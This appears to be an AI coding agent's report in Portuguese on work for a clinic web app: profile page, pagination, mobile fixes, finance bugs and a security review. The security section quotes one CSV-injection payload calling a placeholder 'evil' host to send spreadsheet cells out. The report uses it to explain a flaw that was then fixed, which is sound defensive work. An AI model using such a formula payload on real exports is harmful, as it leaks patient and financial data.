# Relatório — Épico 20: app (mobile, perfil, menu vazio e paginação)

Branch: `feat/app-mobile-perfil` (base `dev` em `d4ed3f4`, já com o Épico 19).
Escopo: `apps/web`, mais `@repo/ui` (componente de paginação), `@repo/core`
(filtro do ledger, agora testável) e `@repo/contracts` (schemas de perfil e de
exportação).

---

## Skills disponíveis (conferido no início, como o prompt pede)

| Skill | Disponível | Usada aqui |
|---|---|---|
| `conserta-design-ruim` | sim | sim — Bloco 4 |
| `design:ux-copy` (plugin) | sim | não usei a skill: a copy nova é microcopy de formulário, e o Épico 9 já fixou a régua de linguagem do app (2ª pessoa, sem gênero, zero travessão). Segui a régua. |
| `anima-ai` | sim | não foi preciso: nenhum elemento novo anima. O que mexi (header da agenda, grade de métricas) já usava os tokens de motion. |
| `copywriting-persuasivo` | sim | não (é do site, Épico 19) |
| `3d-wow` | sim | não |

Nenhuma skill faltou.

---

## Resumo

Os dois P0 entregues, mais paginação, os dois bugs do financeiro e a revisão
mobile das telas que o prompt apontou. **Nada foi redesenhado.**

Dois blocos ficaram **parciais e estão declarados abaixo**: a paginação do
kanban de pacientes e a da agenda — os dois eram "avalie" no prompt, e a
avaliação está registrada com a decisão.

---

## Bloco 1 (P0) — menu de 3 pontos vazio

Confirmado exatamente como você descreveu, em
[team-client.tsx](apps/web/components/ajustes/team-client.tsx): os dois itens
estavam sob `{!self && …}`, e na própria linha o `DropdownMenuContent`
renderizava um popover vazio com o gatilho ainda lá.

**As duas correções, feitas as duas:**

1. **Gatilho sem ação não existe.** A lista de itens agora é montada antes do
   render, num componente `MemberActions`; com zero itens ele devolve `null`.
2. **A própria linha ganhou ação útil:** "Editar meu perfil", que leva para
   `/ajustes/perfil` (Bloco 2). Com isso o menu nunca fica vazio *por ter
   conteúdo legítimo*, que é melhor do que sumir.

**Varredura do mesmo padrão no app inteiro** — auditei os 7
`DropdownMenuContent` de `apps/web`:

| Local | Pode ficar vazio? |
|---|---|
| `ajustes/team-client.tsx` | **era o bug** · corrigido |
| `app-shell.tsx` (Mais, na tab bar) | não — "Sair" é incondicional, e o separador já era guardado |
| `app-shell.tsx` (notificações) | não — label incondicional + empty state próprio |
| `app-shell.tsx` (usuário) | não — label, Perfil e Sair incondicionais |
| `patients/board.tsx` (coluna) | não — "Renomear" incondicional; o resto usa `disabled` |
| `patients/board.tsx` (Mover para) | não — label incondicional e `allStages` nunca vazio |
| `financeiro/finance-tabs.tsx` (×2) | não — itens incondicionais, o menu inteiro é que é condicional |

**O board de pacientes já fazia o certo** e virou a referência: quando a ação
existe mas não pode ser usada agora, o padrão é `disabled` no item, não
remover. Remoção condicional só quando a ação **não existe** para aquele
papel — e aí o gatilho vai junto.

---

## Bloco 2 (P0) — perfil do usuário

Nova rota `/ajustes/perfil` +
[profile-client.tsx](apps/web/components/ajustes/profile-client.tsx) +
[lib/actions/profile.ts](apps/web/lib/actions/profile.ts).

Um cartão por assunto, de propósito: cada um tem consequência diferente (nome
é cosmético, CRM é pré-requisito de assinatura, senha derruba sessões, e-mail
é identidade de login). Um formulão com um "Salvar" esconderia isso.

| Item | Como ficou |
|---|---|
| **Nome** | Edição direta. Revalida o layout (`revalidatePath("/", "layout")`), então reflete no avatar, na sidebar e na lista de equipe. |
| **CRM** | `updateMyCrm` **mudou** de `actions/signature.ts` para `actions/profile.ts`. O gate é o mesmo (`signature:create`), e o diálogo de conexão do certificado agora só reaproveita a action. O cartão só aparece para quem assina. |
| **Senha** | `auth.api.changePassword` do Better Auth, com senha atual obrigatória (quem confere o hash é a biblioteca) e `revokeOtherSessions: true`. Conta só-Google recebe um cartão explicando que a senha é do Google. |
| **E-mail** | **Fluxo pronto do Better Auth**, habilitado em `lib/auth.ts`. Não precisei improvisar. |
| **Tema** | `ThemeToggle` de `@repo/ui` ganhou lar permanente. |

### O e-mail, com a armadilha tratada

O Better Auth tem `user.changeEmail` com `sendChangeEmailConfirmation`: o link
vai para o e-mail **atual** e o endereço só muda depois do clique. É a versão
segura — quem perdeu a caixa nova não fica sem conta, e quem roubou uma sessão
aberta não sequestra o login.

**Mas essa garantia é condicional**, e isso só apareceu quando fui ler o
código da biblioteca no `/security-review`: o caminho do "link para o e-mail
atual" só é escolhido quando `emailVerified === true`. Com a conta não
verificada, o Better Auth cai no fluxo que manda o link para o e-mail **novo**
— e aí uma sessão roubada vira tomada de conta.

Não encontrei caminho hoje para ter sessão viva com `emailVerified` falso (o
signup não autentica antes de verificar). Ainda assim **coloquei a trava
local**: `requestEmailChange` lê `emailVerified` e recusa a troca se for
falso. Garantia de segurança inferida do código de uma dependência não é
garantia.

### Segurança das actions

**Nenhuma action deste arquivo aceita `userId` do cliente.** Não é convenção,
é a régua do Épico 14. Verificado por grep:

```
$ grep -n "userId" lib/actions/profile.ts | grep -v "ctx.userId"
(vazio)

$ grep -n "where: { id:" lib/actions/profile.ts
85:    where: { id: ctx.userId },
115:   where: { id: ctx.userId },
```

Auditoria: `account.password_changed` e `account.email_change_requested`
entram no `AuditLog` do tenant (best-effort — auditoria nunca derruba a
operação que a pessoa pediu). Rate limit por usuário na senha (5 por 15 min) e
no pedido de e-mail (3 por hora).

`skipBillingGate: true` na página: com a assinatura vencida a clínica inteira
cai em `/ajustes/cobranca`, e quem precisa trocar a própria senha nesse
momento ficaria sem caminho.

### Achabilidade

Três portas, como pedido:

1. **Menu do avatar** (topbar). Ele já tinha um item "Perfil" que apontava
   para `/ajustes` — que não tem nada de perfil e ainda é só de ADMIN. Agora
   aponta para o lugar certo e chama "Meu perfil".
2. **Canto inferior da sidebar**: o bloco com avatar + nome era morto (sem
   clique). Virou link.
3. **`/ajustes`**: primeiro item da lista. E no **menu "Mais" da tab bar do
   celular**, onde a sidebar não existe.

Verificado no navegador, autenticado como `secretaria-qa@zyma.dev`:

```
/ajustes/perfil → 200 · 1 <h1> · "Meu perfil"
cartão Nome ✓ · E-mail de acesso ✓ · Senha ✓ · Aparência ✓
cartão CRM p/ SECRETARIA: NÃO renderiza ✓ (não tem signature:create)
aviso "link vai para o e-mail atual" ✓ · badge "Verificado" ✓
```

---

## Bloco 3 — paginação

### Componente único

[`@repo/ui/pagination`](packages/ui/src/pagination.tsx). Server-safe de
propósito: recebe **hrefs**, não callbacks. O estado mora na URL, então
"anterior" e "próxima" são links de verdade — o botão voltar funciona, o link
é compartilhável e o RSC revalida sozinho. Um `<button onClick>` obrigaria
`"use client"` em toda lista e quebraria as três coisas.

Sem página (`totalPages <= 1`) devolve `null` — mesma regra do Bloco 1.
Alvos de 44px; os números somem abaixo de `sm` (7 alvos de 44px não cabem em
320px) e sobram "anterior/próxima", que resolve a navegação real no telefone.

### Cursor ou offset, lista a lista (justificativa que o prompt pede)

| Lista | Escolha | Por quê |
|---|---|---|
| **Consultas** | offset | Ordena por `updatedAt`, que **muda a cada edição da sessão**. Cursor sobre campo mutável é pior que offset: o ponto de corte deixa de existir. |
| **Documentos** | offset | `createdAt` é imutável (documento emitido não muda), então cursor funcionaria e seria mais estável. Escolhi offset porque o `count` do total **já existia** nesta tela (era a única que fazia certo), então o custo é zero, e porque aqui a pessoa procura algo antigo por data — "ir para a página 7" vale mais. |
| **Financeiro** | offset | Ordena por `dueDate`, campo **editável** (mudar vencimento é rotina). Mesmo argumento das consultas. |

Em **todas** entrou `id` como último critério de ordenação. Sem desempate,
dois registros com o mesmo timestamp trocam de lugar entre páginas: um aparece
duas vezes e outro nunca aparece.

### Custo do `count`

Todas as três contam sobre o filtro já escopado por papel e por RLS. Não
adotei "carregar mais sem total" porque nas três telas o total é informação de
produto ("34 lançamentos no filtro"), não enfeite. Índices: o `where` do
financeiro bate em `tenantId + dueDate/paidAt`, e o do documentos em
`tenantId + createdAt` — **não conferi o plano de execução no banco**, fica
declarado abaixo.

### ⚠️ A armadilha: exportação levava a página

**Confirmada e corrigida.** A exportação vivia no cliente
(`finance-tabs.tsx`), mapeando a prop `rows` — que passou a ser a página
visível. O cliente exportaria achando que levou o mês e levaria 25 linhas.

Agora é **server action** `exportFinanceLedger`: refaz a consulta com o
**mesmo `where`** da tela e devolve o conjunto inteiro.

De quebra consertou dois defeitos que já existiam antes deste épico:

- o arquivo **ignorava a aba ativa** (exportava receita, despesa e
  transferência juntas, sempre) — agora corresponde ao que está na tela;
- era limitado ao `take: 1000` da lista **sem avisar ninguém**. Agora o teto é
  20.000 e, se o filtro passar disso, a UI **avisa** com o número real. Cortar
  em silêncio era o bug.

### Agregado é sobre o filtro, não sobre a página

Auditei cada soma e contador das telas paginadas:

- **Consultas**: `sessions.length` e `sessions.filter(...)` viraram duas
  queries `count` próprias.
- **Documentos**: já vinha de `count({ where })`. Mantido.
- **Financeiro**: a consulta do período continua trazendo o **filtro inteiro**
  (é dela que saem recebido, a receber, fluxo diário, aging, ticket médio) e
  uma **segunda** query traz só a fatia da lista. Somar a página seria o mesmo
  bug da exportação, em cima do dinheiro.

### RBAC não fura pelo `count` nem pela paginação

O `where` do ledger virou **fonte única** em
[`@repo/core`](packages/core/src/finance/ledger-query.ts) — lista, contagem,
agregados e exportação usam o mesmo objeto. Foi para lá justamente porque
`apps/web` não tem suíte de teste.

**14 testes novos** em `packages/core/src/finance/ledger-query.test.ts`,
cobrindo os dois itens que o DoD exige por escrito:

```
✓ MEDICO (read_own) só enxerga as próprias linhas
✓ MEDICO não escapa mandando ?profissional= de outra pessoa
✓ SECRETARIA (record_income) nunca vê despesa
✓ ADMIN (read_all) vê tudo e pode filtrar por profissional
✓ o total conta só as linhas dele, não as da clínica
✓ nenhuma página vaza linha alheia, e as páginas cobrem tudo sem repetir
✓ o conjunto exportado é maior que uma página e igual ao filtro
✓ a exportação de um MEDICO continua limitada às linhas dele
✓ o filtro da URL entra na exportação (não é "exportar tudo")
✓ página inválida cai em 1 · além do fim gruda na última · vazia tem 1 página
✓ financePeriod: sem datas usa o mês corrente / respeita o filtro
```

O teste de páginas usa 30 linhas em páginas de 7 (não divide, então a última é
parcial) e verifica que a união das páginas é **exatamente** o conjunto
visível, sem repetição e sem buraco.

### Pacientes e Agenda — a avaliação, e o que NÃO fiz

O prompt pedia "avalie" nas duas. Avaliei, e **não** implementei paginação em
nenhuma. Motivo em cada caso:

**Pacientes (kanban).** Board não pagina: a pessoa arrasta cartão entre
colunas, e "página 2 da coluna Em tratamento" não é um conceito que exista na
cabeça de quem usa. O caminho certo é limite por coluna com "carregar mais"
por coluna. **Não fiz** porque hoje o filtro e a busca do board são
`useState` puro, filtrando em memória: paginar por coluna exige antes mover
esse estado para a URL e o filtro para o servidor, e isso é uma refatoração de
comportamento no meio de um épico que manda não redesenhar. Fica como tarefa
própria, com escopo claro.

**O que eu fiz na tela de pacientes**, porque é bug de verdade e é barato: a
consulta de agendamentos não tinha `where` **nem** `take` — trazia **todo
agendamento histórico da clínica** só para montar "última consulta / próximo
retorno". Era a maior leitura do app e crescia para sempre. Agora tem janela
de ±1 ano (exatamente o que o mapa usa) e teto de 5.000.

**Agenda.** Já é por janela de data, então o prompt estava certo em suspeitar
que estivesse resolvido. **Mas achei um bug ao conferir**: a janela é de ±120
dias a partir de **"agora"**, não da data navegada, e `anchor`/`view` são
`useState` — ou seja, navegar para além de ±120 dias **renderiza uma agenda
vazia sem avisar**, como se não houvesse consulta nenhuma. Não é paginação, é
correção de janela + estado na URL. **Não corrigi neste épico** para não
misturar com a reorganização visual do header que fiz na mesma tela (Bloco 4);
está anotado como pendência com a causa exata.

---

## Bloco 4 — revisão mobile

Auditoria pela `conserta-design-ruim`, viewport primeiro.

| Ponto do prompt | Estado que encontrei | O que fiz |
|---|---|---|
| `/financeiro`: toolbar de ~7 linhas | Reestruturada no Épico 16, **mas com um defeito**: o comentário prometia "filtros fechados no celular" e o `open` do `<details>` era **literal**. `open` é atributo, não classe — media query não desliga. Na prática o telefone continuava abrindo com ~5 linhas de filtro antes do conteúdo. | Estado controlado, medido uma vez na montagem. SSR continua aberto de propósito (sem JS, filtro escondido atrás de um `<summary>` que ninguém abre seria pior). |
| `/agenda`: h1 + 7 controles no mesmo `flex-wrap justify-center` | **Confirmado**, intocado. | Três faixas com papéis distintos: (1) título + ações, (2) navegação de período, (3) visualização e filtro. Saiu o `ml-auto` que, com `justify-center`, era o que jogava tudo fora do eixo. O select de profissional passou a ser largura total no celular e 44px de altura. |
| Repasses: tabela `min-w-[560px]` sem variante mobile | **Confirmado.** | Variante de **lista** abaixo de `sm`: cada profissional vira um card com o repasse em destaque. Rolar a tela de lado para ler dinheiro é o último lugar onde se quer adivinhar coluna. A tabela volta a partir de `sm`. |
| Busca global some abaixo de 640px | **O prompt está desatualizado.** A busca desktop é `hidden sm:block`, mas existe substituto: um ícone de lupa no topbar que expande um overlay de busca (`app-shell.tsx`), `sm:hidden`. Não está no `MobileTabBar`, mas não sumiu. | Nada. Registrado aqui. |
| `MetricCard` unificado? | O **componente** já era único. As **grades** não: havia `grid-cols-2 lg:grid-cols-5`, `sm:grid-cols-2 lg:grid-cols-4` e `sm:grid-cols-3`, com `gap` 3 num lugar e 4 em outro. No caso de 5 cards, entre 768 e 1024px sobrava **um card órfão** na terceira linha — exatamente o que você apontou. | Novo `MetricGrid` em `components/dashboard/metric-card.tsx`, com degraus por contagem de cards. Os 5 cards agora fazem `2 → 3 (md) → 5 (lg)`: sem órfã entre 768 e 1024. Aplicado nos 5 lugares. |

**Escala tipográfica**: o número do `MetricCard` era `text-3xl` fixo (30px).
Num card de meia largura em 375px, valor em reais quebrava em duas linhas.
Agora é `text-2xl sm:text-3xl` — ajuste no **componente**, não em cada tela.

**Alvo de toque**: os chips de categoria em Ajustes → Financeiro tinham dois
`::after` de 44px encostados (renomear e excluir), o que causa toque errado.
Viraram um alvo largo (o chip) mais um botão real de 44px, separados.

---

## Bloco 5 — bugs do financeiro

**5.1 — toast mentindo. Corrigido.** O servidor **arquiva** quando a categoria
tem lançamentos e **exclui** quando não tem, mas devolvia `{ ok: true }` mudo,
e a UI dizia "Categoria removida." sempre. A action agora devolve
`{ archived, transactions }` e o toast conta o que de fato aconteceu:

> "Categoria arquivada. Ela tem 12 lançamentos e some das listas novas, mas
> continua no histórico."

**5.2 — trava órfã. Decisão: EXPOR o renomear.** O servidor bloqueava renomear
categoria `system`, mas a UI nunca ofereceu renomear categoria nenhuma — a
trava protegia uma ação que não existia. Descobri que o `CategoryDialog` **já
sabia editar** (tem branch de `editing`, manda o `id`, o título muda para
"Editar categoria"); o que faltava era alguém abri-lo com uma categoria.

Expus em vez de remover a trava porque a trava é **correta**: os lançamentos
automáticos de consulta e de repasse dependem do nome das categorias padrão.
Agora clicar no chip renomeia; categoria do sistema não é clicável.

Um detalhe que apareceu junto: o campo "Tipo" do diálogo ficava editável ao
editar, mas o `upsertFinanceCategory` só grava o **nome** no update — trocar o
tipo não fazia nada. Agora vem desabilitado ao editar, com a explicação
(trocar receita↔despesa reclassificaria todo lançamento já feito).

---

## `/security-review` — o que saiu dele

Rodado sobre o diff. Duas coisas voltaram e **as duas foram corrigidas**:

**1. CSV injection na exportação do financeiro** (CWE-1236). `descricao`,
`categoria`, `conta`, `profissional` e `paciente` são texto livre, e Excel e
LibreOffice avaliam como **fórmula** qualquer célula que comece com `=`, `+`,
`-`, `@`, TAB ou CR. Cenário concreto: a recepção — o papel de menor
privilégio que escreve no ledger — cria uma receita com
`=HYPERLINK("https://evil/?d="&A2&B2,"abrir")` na descrição; a gestão exporta
o mês e abre; a fórmula roda no computador de quem abriu, com acesso às outras
células do extrato (nomes de paciente, valores).

Corrigido com um `safeCell()` no **servidor**, onde as linhas são montadas —
vale para o CSV, para o XLSX e para qualquer consumidor futuro. (O `Papa.unparse`
é anterior a este épico; entra aqui porque agora existe um único lugar onde
essas linhas nascem, e porque a exportação passou a cobrir o filtro inteiro.)

**2. Troca de e-mail com garantia herdada da biblioteca.** Descrito no Bloco 2.
Trava local aplicada.

**O que a revisão checou e passou limpo:** IDOR nas actions de perfil (nenhuma
aceita `userId`); senha atual realmente exigida; RBAC do ledger por `?p=`,
`?profissional=` e pela exportação (`{AND: [where, {type}]}` **intersecta**
com a trava de RECEITA da recepção, então `tipo=DESPESA` devolve zero em vez
de alargar); isolamento de tenant (todo domínio novo passa por `tenantDb()`;
`prisma` cru só em tabelas de auth); `resolvePage` clampando; injeção na rota
pública de contato (o `replyTo` é e-mail validado por Zod, e a entrega é pela
API HTTPS do Resend, então não há header injection SMTP); e logging (nada de
segredo ou PII).

---

## Verificação (DoD)

- [x] Skills disponíveis listadas no início
- [x] Nenhum gatilho de menu renderiza sem ação — os 7 do app auditados
- [x] Perfil: nome, CRM, senha e tema editáveis
- [x] E-mail com verificação (fluxo do Better Auth) **mais** a trava local de
      `emailVerified`, que a revisão de segurança mostrou ser necessária
- [x] Actions de perfil alteram só o próprio usuário; nenhum `userId` do
      cliente (provado por grep, acima)
- [x] Paginação em consultas, documentos e financeiro · estado na URL · padrão
      único em `@repo/ui`
- [~] Pacientes e agenda: **avaliados e não implementados**, com justificativa
      e pendência registrada (seção do Bloco 3)
- [x] **Teste provando que a exportação leva o filtro inteiro, não a página**
- [x] **Teste provando que MEDICO com `read_own` fica isolado em todas as
      páginas e no total**
- [x] Toast de categoria dizendo a verdade
- [x] `pnpm lint` (6/6), `check-types` (7/7), `test` (4/4 · 144 testes),
      `build` (3/3) verdes pelo turbo
- [x] `/security-review` rodado; os dois achados corrigidos
- [ ] **Zero scroll horizontal de 320 a 428px em todas as páginas do `(app)`:
      NÃO verificado.** Ver abaixo.

---

## O que eu não consegui verificar

- **Zero scroll horizontal no `(app)` não foi medido.** No Épico 19 eu consegui
  medir o site inteiro porque as páginas são públicas: dá para carregá-las em
  iframes e varrer elemento a elemento. O app exige sessão, e as páginas do
  `(app)` recusam ser embutidas em iframe. Medi por leitura de código e
  corrigi o que estava explícito (tabela de repasses, header da agenda, grades
  de métrica), **mas não tenho o número**. Não vou dizer "zero scroll
  horizontal" sem ter medido.
- **Nada foi visto em tela.** `document.visibilityState` é `"hidden"` no painel
  de preview: ele não pinta, screenshot estoura timeout. Validei por tipos,
  lint, testes, build e HTML servido (autenticado). **A aparência depende do
  seu olho** — em especial as três faixas novas do header da agenda e a lista
  de repasses no celular.
- **Os gates de ADMIN puro seguem provados por teste unitário**, não por
  request: continua não existindo conta ADMIN com senha conhecida. A conta de
  QA disponível é SECRETARIA, então o cartão de CRM e as telas de gestão foram
  exercitados pelo lado de quem **não** pode vê-los (o que prova a negação, não
  a permissão).
- **Plano de execução do `count` no banco não foi conferido.** Sei quais
  índices existem, não medi a consulta com dados de verdade.
- **A troca de e-mail não foi testada de ponta a ponta**: exigiria receber o
  e-mail de confirmação, e o domínio do Resend ainda não existe (mesma
  limitação do Épico 19). O caminho até o envio foi verificado; o clique no
  link, não.

## Pendências que este épico deixa (com a causa, não só o nome)

1. **Agenda: janela de ±120 dias é a partir de "agora", não da data navegada**
   (`app/(app)/agenda/page.tsx`), e `anchor`/`view` são `useState`. Navegar
   além disso mostra agenda vazia sem avisar. Correção: mover `anchor`/`view`
   para `searchParams` e calcular a janela em volta do anchor.
2. **Kanban de pacientes: carregar por coluna.** Exige antes mover busca e
   filtro do board de `useState` para a URL e para o servidor.
3. **Despesa recorrente** (Bloco 2 do Épico 18) segue de fora, como o prompt
   mandou. Sem ela o ponto de equilíbrio continua zerado para quem não
   cadastrou nada na mão.
4. **Resumo mensal por categoria exportável** (Épico 18) segue aberto.
5. **Borda de campo reprova WCAG 1.4.11** — achado do Épico 19 que também vale
   para o app inteiro: `--input-border` dá 1,87:1 no tema claro (mínimo 3:1).
   Correção calculada e mantida no relatório do 19, **aguardando sua decisão**
   porque muda todo campo do app.
